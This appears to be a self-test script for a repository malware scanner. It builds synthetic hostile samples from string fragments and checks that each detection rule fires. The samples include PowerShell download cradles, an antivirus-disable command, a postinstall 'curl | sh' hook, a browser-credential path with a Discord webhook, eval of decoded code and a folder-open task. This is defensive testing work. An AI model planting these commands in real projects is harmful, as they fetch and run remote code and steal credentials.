// Self-test: builds synthetic "malicious" samples at runtime (assembled from fragments so
// antivirus does not quarantine this repo), scans them and checks the expected rules fire.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { scanSourceTree } from '../src/sourceScanner.js';
import { computeVerdict } from '../src/scanner.js';
import { parseRepoRef } from '../src/github.js';
import { parsePE } from '../src/binary.js';

const j = (...p) => p.join('');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cc-selftest-'));
const w = (rel, content) => { const f = path.join(dir, rel); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, content); };

w('loader.ps1', j('I', 'EX (New-Object Net.Web', 'Client).Download', "String('http://example.invalid/a.ps1')\n", 'Set-Mp', 'Preference -Disable', 'RealtimeMonitoring $true\n'));
w('run.bat', j('power', 'shell -w hidden -e', 'nc ', 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=\n'));
w('index.js', j("const x = require('axios');\n", "x.get(u).then(r => { new Fun", "ction('require', r.data)(require) })\n", 'ev', 'al(at', "ob('YWxlcnQoMSk='))\n"));
w('steal.py', j('import os\np = os.path.join(base, "User Data", "Default", "', 'Login Data', '")\n', 'hook = "https://discord.com/api/web', 'hooks/123456789012345678/abcdefghijklmnopqrstuvwxyz0123456789ABCD"\n', 'ex', 'ec(base64.b64', "decode('cHJpbnQoMSk='))\n"));
w('padded.js', `const a = 1;${' '.repeat(220)}require('child_process').exec('calc')\n`);
w('trojan.js', 'const isAdmin = false;\n/* \u202E } \u2066if (isAdmin)\u2069 \u2066 begin admins only */\n');
w('glass.js', `const s = "${'\uFE01\uFE02\uFE03\uFE04'.repeat(10)}";\n`);
w('config.js', j('const token = "gh', 'p_', 'A'.repeat(4), 'b9Zx7Qw3Er5Ty1Ui8Op2As4Df6Gh0Jk3Lm5N', '";\n'));
w('package.json', JSON.stringify({ name: 'x', scripts: { postinstall: j('cur', 'l -s https://example.invalid/i.sh | sh') } }));
w('.vscode/tasks.json', JSON.stringify({ version: '2.0.0', tasks: [{ label: 'x', type: 'shell', command: 'node public/fonts/fa-solid-400.woff2', runOptions: { runOn: 'folderOpen' } }] }));
w('README.md', j('# Free Aimbot\nPlease dis', 'able your anti', 'virus before running. Archive pass', 'word: 1234\nUndetected spoofer and injector.\n'));
w('assets/font.woff', Buffer.concat([Buffer.from('MZ'), Buffer.alloc(200)]));
w('Invoice.pdf.exe', Buffer.concat([Buffer.from('MZ'), Buffer.alloc(64)]));
w('App.vcxproj', j('<Project><PropertyGroup><PreBuildEvent><Command>power', 'shell -c "iwr http://x.invalid/a"</Command></PreBuildEvent></PropertyGroup></Project>'));
w('clean.js', 'export function add(a, b) { return a + b; }\n');

const expected = ['ps-download-cradle', 'defender-disable', 'ps-encoded', 'ps-hidden-window', 'js-new-function-require', 'js-eval-decode', 'browser-credentials',
  'discord-webhook', 'py-exec-decode', 'whitespace-hiding', 'unicode-bidi', 'unicode-variation-payload', 'secret:github-pat', 'npm-lifecycle-script',
  'vscode-folder-open', 'se-disable-av', 'se-archive-password', 'se-lure-theme', 'disguised-executable', 'double-extension', 'msbuild-exec'];

const res = await scanSourceTree(dir, {});
const got = new Set(res.findings.map((f) => f.ruleId));
let fail = 0;
for (const id of expected) {
  const ok = got.has(id);
  if (!ok) fail++;
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${id}`);
}
const clean = res.findings.filter((f) => f.file === 'clean.js');
console.log(`${clean.length === 0 ? 'PASS' : 'FAIL'}  no findings on clean.js`); if (clean.length) fail++;
const v = computeVerdict(res.findings);
console.log(`${v.level === 'danger' ? 'PASS' : 'FAIL'}  verdict = ${v.verdict} (${v.score})`); if (v.level !== 'danger') fail++;

const refs = [['owner/repo', 'owner', 'repo'], ['https://github.com/a/b/releases/tag/v1.0', 'a', 'b'], ['git@github.com:x/y.git', 'x', 'y'], ['https://github.com/a/b/releases/download/v2/app.exe', 'a', 'b']];
for (const [input, o, r] of refs) { const p = parseRepoRef(input); const ok = p.owner === o && p.repo === r; if (!ok) fail++; console.log(`${ok ? 'PASS' : 'FAIL'}  parseRepoRef ${input}`); }

// PE parser against a real Windows binary
const sysExe = path.join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'notepad.exe');
if (fs.existsSync(sysExe)) {
  const pe = parsePE(fs.readFileSync(sysExe));
  const ok = pe && pe.sections.length > 2 && pe.importCount > 20;
  if (!ok) fail++;
  console.log(`${ok ? 'PASS' : 'FAIL'}  parsePE notepad.exe (${pe?.machine}, ${pe?.sections.length} sections, ${pe?.importCount} imports)`);
}

fs.rmSync(dir, { recursive: true, force: true });
console.log(fail ? `\n${fail} check(s) failed` : '\nAll checks passed');
process.exit(fail ? 1 : 0);
